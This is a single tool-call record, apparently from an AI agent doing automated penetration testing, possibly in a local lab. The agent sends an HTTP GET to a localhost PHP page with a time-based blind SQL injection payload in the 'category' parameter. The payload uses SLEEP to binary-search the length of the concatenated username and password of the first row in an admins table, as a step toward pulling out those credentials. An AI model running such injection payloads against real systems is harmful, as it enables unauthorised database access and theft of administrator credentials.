# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 二分法探测admins表首条记录长度以加速提取

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则长度\u003e20，否则\u003c=20","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' AND IF((SELECT LENGTH(CONCAT(username,0x3a,password)) FROM admins LIMIT 1)\u003e20,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"二分法探测admins表首条记录长度以加速提取","identifier":"sqli_time_blind_extract_length"}
```

